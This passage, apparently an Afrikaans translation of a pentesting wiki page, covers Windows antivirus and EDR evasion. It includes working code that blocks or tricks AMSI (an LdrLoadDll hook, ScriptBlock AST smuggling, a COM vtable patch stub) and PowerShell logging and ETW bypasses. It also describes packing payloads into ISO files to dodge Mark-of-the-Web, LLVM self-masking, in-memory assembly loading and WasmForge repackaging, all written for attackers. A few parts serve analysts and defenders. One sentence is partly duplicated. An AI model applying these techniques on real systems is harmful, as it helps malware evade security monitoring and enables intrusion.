Daar is ook baie ander tegnieke wat gebruik word om AMSI met PowerShell te omseil; kyk na [**hierdie bladsy**](basic-powershell-for-pentesters/index.html#amsi-bypass) en [**hierdie bewaarplek**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) om meer daaroor te leer.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>PowerShell ScriptBlock-vermomming via AST-nodes wat nie ooreenstem nie

’n PowerShell `ScriptBlockAst` kan die **bronomvang** van een ontlede blok met die **uitvoerbare `EndBlock`** van ’n ander kombineer.<sup>[[58]](#references)[[59]](#references)</sup> AMSI en Script Block Logging kan die onskadelike omvang ontvang terwyl PowerShell die vervangde stellings saamstel. die onskadelike omvang terwyl PowerShell die vervangde stellings saamstel.<sup>[[58]](#references)</sup> Anders as die `amsi.dll`-pleisters hierbo, verander dit nie AMSI nie.<sup>[[58]](#references)</sup> Die wanpassing is van toepassing op die vervaardigde scriptblok, nie op daaropvolgende scripts in die proses nie.<sup>[[58]](#references)</sup>

Die volgende onskadelike voorbeeld skep hierdie wanpassing en roep die resultaat aan. Die omvang sê `Hello`; die gekopieerde eindblok voer eerder `World` uit.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Die gepubliseerde PowerShell-brokkies skep `$sb` maar roep dit **nie** aan nie; `& $sb` is nodig om die wanpassing in hierdie selfstandige voorbeeld te wys. Hul ongebruikte `System.Net.WebClient`-inisialisering is nie deel van die AST-meganisme nie.<sup>[[59]](#references)[[60]](#references)</sup> Script Block Logging kan misleidende teks aanteken, maar modulelogging kan steeds opdragte blootlê wat uitgevoer word.<sup>[[58]](#references)[[60]](#references)</sup> Dit is nie ’n volledige omseiling van logging nie. Die afsonderlike [PowerShell-module- en cmdlet-resolusievoorbeeld](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) het ander voorvereistes.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>AMSI COM-skanderingwyser-herleiding in plaas van `AmsiScanBuffer`-pleistering

’n Ander prosesplaaslike omseiling laat die `AmsiScanBuffer`-ingangspunt onaangeraak. In die gerapporteerde 64-bis .NET-laaier word ’n AMSI COM-objek vanaf CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` geskep; `Marshal.GetIUnknownForObject()` lewer die koppelvlakwyser, en die vtable-gleuf by verrekening `0x18` word as die skandeeroproepteiken gebruik. Die laaier pleister ’n inheemse wyser vir `Console.Clear()` met ’n klein x64-stub, verander daardie vtable-inskrywing na die stub onder `VirtualProtect()`, en herstel dan die oorspronklike bladsybeskerming. Beide die 64-bis-wyserwydte en die verwagte COM-uitleg is voorvereistes; dit is nie ’n algemene verrekening vir willekeurige AMSI-koppelvlakke of -bouweergawes nie. Die vroeër waargenome stadiums is [onderteken AppDomainManager-sylaaiertoestellading](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) en [RESX-deserialisering](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Die waargenome stubgrepe is `41 C7 00 01 00 00 00 33 C0 C3`: hulle skryf **1** na die resultaatwyser in `r8` en gee **0** terug in `eax`. Die gerapporteerde bewering dat die skanderingsresultaat `AMSI_RESULT_CLEAN` (0) is, verwar dus die `S_OK`-terugkeerwaarde met die uitvoer-enum. In die gedokumenteerde `AMSI_RESULT`-volgorde is resultaat **1** `AMSI_RESULT_NOT_DETECTED`; dit is steeds onder die opsporingsdrempel.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Blokkeer AMSI deur te verhoed dat amsi.dll laai (LdrLoadDll-haak)

AMSI word eers geïnisialiseer nadat `amsi.dll` in die huidige proses gelaai is. ’n Robuuste, taal-onafhanklike omseiling is om ’n gebruikersmodus-haak op `ntdll!LdrLoadDll` te plaas wat ’n fout teruggee wanneer die aangevraagde module `amsi.dll` is. Gevolglik laai AMSI nooit nie en vind geen skanderings vir daardie proses plaas nie.<sup>[[23]](#references)</sup>

Implementeringsoorsig (x64 C/C++-pseudokode):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Notas
- Werk ewe goed met PowerShell, WScript/CScript en pasgemaakte laaiers (enigiets wat andersins AMSI sou laai).
- Kombineer dit met die invoer van skrifte via stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) om lang opdragreëlspore te vermy.
- Is gebruik deur laaiers wat deur LOLBins uitgevoer word (bv. `regsvr32` wat `DllRegisterServer` aanroep).

Die hulpmiddel **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** genereer ook ’n skrif om AMSI te omseil.
Die hulpmiddel **[https://amsibypass.com/](https://amsibypass.com/)** genereer ook ’n skrif om AMSI te omseil wat handtekeningopsporing vermy deur eiewaarde funksies, veranderlikes en karakteruitdrukkings te ewekansig te maak, en deur ewekansige hoof- en kleinlettergebruik op PowerShell-sleutelwoorde toe te pas om handtekeningopsporing te vermy.

**Verwyder die opgespoorde handtekening**

Jy kan ’n hulpmiddel soos **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** en **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** gebruik om die bespeurde AMSI-handtekening uit die geheue van die huidige proses te verwyder. Hierdie hulpmiddel skandeer die geheue van die huidige proses vir die AMSI-handtekening en oorskryf dit dan met NOP-instruksies, wat dit effektief uit die geheue verwyder.

**AV/EDR-produkte wat AMSI gebruik**

Jy kan ’n lys van AV/EDR-produkte wat AMSI gebruik by **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** vind.

**Gebruik PowerShell-weergawe 2**
As jy PowerShell-weergawe 2 gebruik, sal AMSI nie gelaai word nie, sodat jy jou skrifte kan uitvoer sonder dat AMSI dit skandeer. Jy kan dit soos volg doen:

```bash
powershell.exe -version 2
```

## PS-logging

PowerShell-logging is ’n funksie waarmee jy alle PowerShell-opdragte wat op ’n stelsel uitgevoer word, kan aanteken. Dit kan nuttig wees vir ouditering en probleemoplossing, maar dit kan ook ’n **probleem wees vir aanvallers wat opsporing wil ontduik**.

Om PowerShell-logging te omseil, kan jy die volgende tegnieke gebruik:

- **Deaktiveer PowerShell-transkripsie en modulelogging**: Jy kan ’n hulpmiddel soos [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) hiervoor gebruik.
- **Gebruik PowerShell-weergawe 2**: As jy PowerShell-weergawe 2 gebruik, sal AMSI nie gelaai word nie, sodat jy jou skrifte kan uitvoer sonder dat AMSI dit skandeer. Jy kan dit so doen: `powershell.exe -version 2`
- **Gebruik ’n PowerShell-sessie wat nie bestuur word nie**: Gebruik [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) om PowerShell aan te bied sonder om `powershell.exe` te begin (die benadering wat deur Cobalt Strike se `powerpick` gebruik word). Dit ontduik kontroles wat spesifiek aan die `powershell.exe`-proses gekoppel is, maar deaktiveer nie vanselfsprekend AMSI, Script Block Logging of enige ander PowerShell-verdediging nie; dekking hang af van die looptyd en gasheerimplementering.


## <span class="translation-source-anchor" id="obfuscation"></span>Verduistering

> [!TIP]
> Verskeie verduisteringstegnieke berus op die enkripsie van data, wat die binêre lêer se entropie verhoog en dit vir AV’s en EDR’s makliker maak om op te spoor. Wees versigtig hiermee en pas enkripsie dalk net toe op spesifieke dele van jou kode wat sensitief is of versteek moet word.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Deverduistering van ConfuserEx-beskermde .NET-binêre lêers

Wanneer wanware wat ConfuserEx 2 (of kommersiële vurke) gebruik, ontleed word, is dit algemeen om verskeie beskermingslae teë te kom wat dekompileerders en sandkaste blokkeer.  Die werkvloei hieronder **herstel betroubaar ’n byna oorspronklike IL** wat daarna met gereedskap soos dnSpy of ILSpy na C# gedekompileer kan word.<sup>[[10]](#references)</sup>

1.  Verwydering van peuterbeskerming – ConfuserEx enkripteer elke *metodeliggaam* en dekripteer dit binne die *module* se statiese konstrueerder (`<Module>.cctor`).  Dit herstel ook die PE-kontrolesom, sodat enige wysiging die binêre lêer laat ineenstort.  Gebruik **AntiTamperKiller** om die geënkripteerde metadatatabelle op te spoor, die XOR-sleutels te herwin en ’n skoon samestelling oor te skryf:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Die uitvoer bevat die 6 peuterbeskermingsparameters (`key0-key3`, `nameHash`, `internKey`) wat nuttig kan wees wanneer jy jou eie uitpakker bou.

2.  Herstel van simbole/vloeibeheer – voer die *skoon* lêer aan **de4dot-cex** (’n ConfuserEx-bewuste vurk van de4dot).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Vlae:
     • `-p crx` – kies die ConfuserEx 2-profiel
     • de4dot maak vloeibeheerplatmaking ongedaan, herstel oorspronklike naamruimtes, klasse en veranderlikename, en dekripteer konstantestringe.

3.  Verwydering van instaanmetode-oproepe – ConfuserEx vervang direkte metode-oproepe met liggewig-omhulsels (ook bekend as *instaanoproepe*) om dekompilering verder te bemoeilik. Verwyder dit met **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Ná hierdie stap behoort jy normale .NET-API’s soos `Convert.FromBase64String` of `AES.Create()` te sien in plaas van ondeursigtige omvoufunksies (`Class8.smethod_10`, …).

4.  Handmatige opruiming – voer die resulterende binêre lêer onder dnSpy uit en soek na groot Base64-blokke of gebruik van `RijndaelManaged`/`TripleDESCryptoServiceProvider` om die *werklike* loonvrag op te spoor. Die wanware stoor dit dikwels as ’n TLV-geënkodeerde greep-skikking wat binne `<Module>.byte_0` geïnisialiseer word.

Die ketting hierbo herstel die uitvoeringsvloei **sonder** dat die kwaadwillige voorbeeld uitgevoer hoef te word – nuttig wanneer jy op ’n vanlyn werkstasie werk.

> 🛈  ConfuserEx skep ’n pasgemaakte kenmerk genaamd `ConfusedByAttribute` wat as ’n IOC gebruik kan word om voorbeelde outomaties te triageer.

#### <span class="translation-source-anchor" id="one-liner"></span>Eenreël-opdrag
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C#-verdoeselaar**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Die doel van hierdie projek is om ’n oopbronvurk van die [LLVM](http://www.llvm.org/)-samestellingsuite te bied wat verbeterde sagtewaresekuriteit kan verskaf deur middel van [kodeverdoeseling](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) en beskerming teen peuterwerk.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator demonstreer hoe die `C++11/14`-taal gebruik kan word om tydens samestelling verdoeselde kode te genereer sonder enige eksterne nutsmiddel en sonder om die samesteller te wysig.
- [**obfy**](https://github.com/fritzone/obfy): Voeg ’n laag verdoeselde bewerkings by wat deur die C++-sjabloonmetaprogrammeringsraamwerk gegenereer word, wat die lewe vir iemand wat die toepassing wil kraak ’n bietjie moeiliker maak.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz is ’n x64-binêre verduisteraar wat verskeie PE-lêers kan verduister, insluitend: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame is ’n eenvoudige metamorfiese kode-enjin vir arbitrêre uitvoerbare lêers.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator is ’n fynkorrelige kodeverdoeselingsraamwerk vir LLVM-ondersteunde tale wat ROP (return-oriented programming) gebruik. ROPfuscator verdoesel ’n program op die samestellingskodeniveau deur gewone instruksies in ROP-kettings om te skakel, wat ons natuurlike begrip van normale beheervloei verydel.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt is ’n .NET PE-kripeerder wat in Nim geskryf is.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor kan bestaande EXE/DLL-lêers na shellcode omskakel en dit dan laai

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM-samestellerondersteunde selfmaskering per funksie

In plaas daarvan om ’n hele inplanting slegs te masker terwyl dit slaap, kan ’n gewysigde LLVM X86-agterkant geselekteerde funksies XOR-masker wanneer hulle onaktief is. Die Function Peekaboo-PoC kies ontmaskerde name wat `REG_` bevat, voeg posisie-onafhanklike toegangs-/uittree-stompe rondom die finale masjienkode in, en lewer een gedeelde maskerhanteerder in `.text`; handtekeninge op bronkodeniveau en die Windows x64-aanroepkonvensie bly onveranderd.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Agterkantbeheervloeitransformasie

Dit hoort ná instruksiekeuse en optimalisering, omdat die transformasie **elke gegenereerde terugkeer** moet dek en die presiese x86-uitleg moet ken. ’n `MachineFunctionPass` voor kodegenerering vind die laaste `MachineInstr::isReturn()`, verwyder dit sodat die finale pad na die aangehegte epiloog deurval, en vervang vroeëre terugkeerpunte met `JMP_1 handler`. Behou enige deur die samesteller gegenereerde stapel-/raamafbreekkode wat voor elke terugkeer kom; herlei slegs die terugkeerinstruksie self.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` en `emitFunctionBodyEnd()` stuur die per-funksie-stubs uit, terwyl `emitEndOfAsmFile()` die hanteerder uitstuur. Simbole wat tussen uitstuurfases gedeel word, laat ’n proloogvertakking toe om na sy latere epiloog te spring; skryf vir ’n handmatig uitgestuurde nabygeleë `je` `0F 84` gevolg deur die viergreep-MC-uitdrukking `target - address_after_je`. Oproepe en spronge na die hanteerder kan eerder as `MCInst`-objekte uitgestuur word (`CALL64pcrel32` en `JMP_1`). ’n Pas moet `false` teruggee vir ’n nie-geselekteerde funksie wanneer dit niks verander het nie; die PoC gee verkeerdelik `true` terug op daardie pad.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadata en voor-CRT-inisialisering

Die PoC plaas ’n XOR-sleutel en 16-greep-rekords wat ’n deur die laaier herbaseerde funksiewyser plus ’n looptydlengte bevat, in `.funcmeta`. Hoewel die C-veld ’n `uint32_t` is, verkry die hanteerder toegang tot ’n QWORD by rekordverskuiwing `+8`, en gebruik dit die lengte en sy opvulling; daarna verskuif dit rekords met `0x10`. PE-afdelingsname beslaan slegs agt grepe, dus sien die looptydopsoek `.funcmet`. ’n Eksterne pleisterprogram voeg ’n uitvoerbare `.stub` by, stoor die ou toegangspunt-RVA in die stub en herlei `AddressOfEntryPoint`; die PIC-stub kry die beeldbasis van `gs:[0x60]` → `[PEB+0x10]`, ontleed PE32+-invoere om ’n reeds ingevoerde `VirtualProtect` op te los, en loop voor die CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Inisialisering stel ’n sentinel in `gs:[0xE8]` en roep elke metadatafunksie aan. Die permanent leesbare proloog teken die funksiebegin in `gs:[0xF0]` aan, bespeur die sentinel en slaan die nog onontsleutelde liggaam oor. Die epiloog gebruik dan `call handler`; nadat die hanteerder 13 registers (`0x68` grepe) gestoor het, is die terugkeeradres by `[rsp+0x68]` die einde van die getransformeerde funksie, sodat `end - start` in sy metadatarekord geskryf kan word. Die stub maak die sentinel skoon en spring na `ImageBase + original_entry_point_RVA` nadat al die liggame gemasker is.<sup>[[38]](#references)[[39]](#references)</sup>

Tydens ’n normale oproep roep die proloog dieselfde simmetriese hanteerder aan om die liggaam te dekodeer. Die finale pad loop oor in die aangehegte epiloog, terwyl elke vroeëre terugkeer reguit na die gedeelde hanteerder spring. Die normale epiloog gebruik ook `jmp handler` eerder as `call`, sodat die hanteerder se `ret` ná hermaskering die oorspronklike oproeper se terugkeeradres verbruik en die funksieresultaat in `RAX` behou.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Maskeringsprimitief en ontledingsaanwysers

Die hanteerder vind die huidige rekord, slaan die vaste sigbare proloog oor (`0x46` grepe in hierdie bou), verander die res na `PAGE_EXECUTE_READWRITE`, XOR dit greep vir greep met die lae sleutelgreep, en stel dit dan op `PAGE_EXECUTE_READ`. Dieselfde lus dekodeer dus met ingang en enkodeer met elke normale uitgang.<sup>[[38]](#references)[[39]](#references)</sup>

Hoësein-aanwysers vir hierdie ontwerp sluit in:<sup>[[38]](#references)[[39]](#references)</sup>

- ’n toegangspunt binne ’n uitvoerbare `.stub` en ’n `.funcmet`-afdeling met ’n sleutel plus herbaseerde `.text`-wysers;
- PEB-, invoertabel- en afdelingstabelontleding voor die CRT, gevolg deur oproepe via elke metadatapointer;
- identiese `call`/`pop`-PIC-proloë en talle terugkeerplekke wat na een hanteerder herlei word;
- skryf na `gs:[0xE8]`, `gs:[0xF0]` en `gs:[0xF8]`, gevolg deur herhaalde `VirtualProtect`-oorgange en byte-vir-byte-XOR-skrywings na uitvoerbare bladsye wat deur die image gerugsteun word.

Dit is ontduiking van geheueskandeerders, nie kriptografiese beskerming nie: die gelapte lêer bevat steeds die oorspronklike onversluierde liggaam, en ’n ontfouter kan by `VirtualProtect` of die XOR-lus breek en die aktiewe funksie stort. Die enkelgreep-XOR, leesbare metadata en vaste `0x46`-grens maak vanlyn-herwinning ook eenvoudig.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Die PoC se TEB-gleuwe is thread-plaaslik, maar die gewysigde kodebladsye is proseswyd. Gelyktydige of rekursiewe toegang kan dus instruksies weer omskakel terwyl ’n ander aanroeping uitgevoer word; uitsonderings en nie-plaaslike uitgange kan ook die her-maskering omseil. ’n Robuuste implementering moet oorgange sinchroniseer, die beskerming herstel wat werklik via `lpflOldProtect` teruggegee is, hardgekodeerde stub-lengtes vermy, beide `call`- en `jmp`-paaie vir x64-stapelbelyning oudit, en `FlushInstructionCache` aanroep nadat uitvoerbare grepe herskryf is. Microsoft maak die oproeper uitdruklik verantwoordelik vir instruksiekas-samehang wanneer uitvoerbare kode gewysig word.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen en MoTW

Jy het dalk hierdie skerm gesien wanneer jy sommige uitvoerbare lêers van die internet aflaai en dit uitvoer.

Microsoft Defender SmartScreen is ’n sekuriteitsmeganisme wat bedoel is om die eindgebruiker te beskerm teen die uitvoering van potensieel kwaadwillige toepassings.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen werk hoofsaaklik volgens ’n reputasiegebaseerde benadering, wat beteken dat toepassings wat nie gereeld afgelaai word nie, SmartScreen sal aktiveer en sodoende die eindgebruiker waarsku en keer om die lêer uit te voer (hoewel die lêer steeds uitgevoer kan word deur op Meer inligting -> Voer in elk geval uit te klik).

**MoTW** (Mark of The Web) is ’n [NTFS-alternatiewe datastroom](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) met die naam Zone.Identifier wat outomaties geskep word wanneer lêers van die internet afgelaai word, saam met die URL waarvandaan dit afgelaai is.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Kontroleer die Zone.Identifier-ADS vir ’n lêer wat van die internet afgelaai is.</p></figcaption></figure>

> [!TIP]
> Dit is belangrik om daarop te let dat uitvoerbare lêers wat met ’n **vertroude** ondertekeningsertifikaat onderteken is, **nie SmartScreen sal aktiveer nie**.

’n Baie doeltreffende manier om te keer dat jou loonvragte die Mark of The Web kry, is om hulle in ’n soort houer, soos ’n ISO, te verpak. Dit gebeur omdat Mark-of-the-Web (MOTW) **nie** op **nie-NTFS** -volumes toegepas kan word nie.

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) is ’n hulpmiddel wat loonvragte in uitvoerhouers verpak om Mark-of-the-Web te ontduik.

Voorbeeldgebruik:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Hier is ’n demonstrasie van hoe om SmartScreen te omseil deur loonvragte in ISO-lêers te verpak met [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) is ’n kragtige aantekenmeganisme in Windows wat toepassings en stelselkomponente toelaat om **gebeurtenisse aan te teken**. Sekuriteitsprodukte kan dit egter ook gebruik om kwaadwillige aktiwiteite te monitor en op te spoor.

Soortgelyk aan hoe AMSI gedeaktiveer (omseil) word, is dit ook moontlik om die **`EtwEventWrite`** -funksie van die gebruikersruimteproses onmiddellik te laat terugkeer sonder om enige gebeurtenisse aan te teken. Dit word gedoen deur die funksie in die geheue te lap sodat dit onmiddellik terugkeer, wat ETW-aantekening vir daardie proses effektief deaktiveer.

Jy kan meer inligting vind in **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) en [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C#-samestellingrefleksie

Dit is al geruime tyd bekend dat C#-binaries in die geheue gelaai kan word, en dit is steeds ’n baie goeie manier om jou na-uitbuitingsnutsgoed te laat loop sonder om deur AV opgespoor te word.

Aangesien die loonvrag direk in die geheue gelaai word sonder om die skyf aan te raak, hoef ons net bekommerd te wees oor die regstelling van AMSI vir die hele proses.

Die meeste C2-raamwerke (sliver, Covenant, metasploit, CobaltStrike, Havoc, ens.) bied reeds die vermoë om C#-samestellings direk in die geheue uit te voer, maar daar is verskillende maniere om dit te doen:

- **Vurk\&Voer uit**

Dit behels dat **'n nuwe offerproses geskep word**, jou kwaadwillige kode ná uitbuiting in daardie nuwe proses ingevoeg word, jou kwaadwillige kode uitgevoer word en die nuwe proses beëindig word wanneer dit klaar is. Dit hou sowel voordele as nadele in. Die voordeel van die fork-and-run-metode is dat die uitvoering **buite** ons Beacon-inplantingsproses plaasvind. Dit beteken dat as iets tydens ons aksie ná uitbuiting verkeerd loop of opgespoor word, daar 'n **veel groter kans** is dat ons **inplanting sal oorleef.** Die nadeel is dat jy 'n **groter kans** het om deur **gedragsgebaseerde opsporing** gevang te word.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Inlyn**

Dit gaan daaroor om die kwaadwillige kode ná uitbuiting **in sy eie proses** in te voeg. Op dié manier kan jy vermy om 'n nuwe proses te skep en dit deur AV te laat skandeer, maar die nadeel is dat as iets verkeerd loop met die uitvoering van jou loonvrag, daar 'n **veel groter kans** is dat jy **jou Beacon verloor** , aangesien dit kan omval.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> As jy meer oor die laai van C#-samestellings wil lees, kyk gerus na hierdie artikel [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) en hul InlineExecute-Assembly-BOF ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Jy kan ook C#-samestellings **vanuit PowerShell** laai; kyk na [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) en [S3cur3th1sSh1t se video](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Herverpakking van .NET-gereedskap met NativeAOT WebAssembly (WasmForge)

Gewone `execute-assembly`-tegnieke behou herkenbare MSIL en inisialiseer uiteindelik 'n CLR. **WasmForge** verander eerder die uitvoeringsomgewing: dit migreer 'n C#-projek na die eksperimentele NativeAOT-LLVM WASI-teiken, stel dit vooraf na WebAssembly saam en sluit daardie module in 'n Wazero-gebaseerde Windows PE-gasheer in. Die gevolglike proses benodig nie die teiken se CLR, JIT of `dotnet`-gasheer nie, daarom verloor reëls wat slegs op name van bestuurde samestellings, CLR-laai, AMSI of .NET ETW gebaseer is, direkte sigbaarheid. Dit is 'n ontduikings-/verpakkingstegniek, nie 'n omseiling van 'n voorreggrens nie—die gas behou die oorspronklike gereedskap se toestemmings en waarneembare bedryfstelselgedrag.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Bou van 'n C#-projek

Die aanbevole boumetode is die projek se Docker-omgewing, omdat dit die .NET 10 SDK, NativeAOT-LLVM-werklading, WASI SDK 24.0, skakelaar en ondertekeningsafhanklikhede insluit. 'n `.csproj` word outomaties opgespoor; die eenmalige bou voer migrasie, versoenbaarheidspatching, WASM-samestelling, PE-smee en ondertekening uit.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Vir probleemopsporing of die hersiening van gegenereerde kode, verdeel die proses in `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm`, en 'n finale `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Die boubeeld gebruik ook 'n `wasm-component-ld`-omhulsel om die WASI Preview 2-komponentkodering te vermy en die gewone module te produseer wat die ingebedde looptydomgewing verwag.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Koppeling van wasm32-C# aan x64 Win32

Dit is nie 'n deursigtige hersamestelling nie. NativeAOT-WASI het nie sekere Windows-gerigte BCL-funksies nie, of verander hulle, en 'n wasm32-gas ken gewoonlik viergreep-aanwysergleuwe toe, terwyl x64-API's agtgreep-aanwysers kan teruggee. WasmForge hanteer albei probleme met die volgende gegenereerde lae:<sup>[[44]](#references)</sup>

1. ’n Bronpleister herstel AOT-spesifieke semantiese verskille en herlei onondersteunde oproepe na die register, pype, WMI, identiteit, gidsdienste, lêerweergawes, LSA en soortgelyke funksies na `Wf*`-helpers.
2. ’n P/Invoke-skandeerder genereer NativeAOT-`DirectPInvoke`-karterings sodat `[DllImport]`-oproepe aan gekoppelde C-brugsimbole bind, eerder as om die verklaarde DLL dinamies binne die gas te laai.
3. Gasheergebonde wysers gebruik `ulong` in C# en `uint64_t` in C. ’n Generiese verspreider stuur die oproep aan die gasheer se Win32-hanteerder deur; ’n `out8_mask` merk egte uitvoergleuwe van agt grepe waarvan die boonste helftes behou moet word. Uitsette in ongemerkte wasm32-vorm gebruik momentopname-/herstelbeskerming sodat ’n x64-skryfbewerking nie die aangrensende vier grepe kan beskadig nie.
4. Toegewyde gasheerbrûe hanteer bewerkings wat nie by generiese stelseloproepversending pas nie, soos toegang tot LSA-kaartjiekas, Kerberos-/BCrypt-bewerkings met gestruktureerde resultate, TCP-KDC-verkeer en LDAP-navrae.

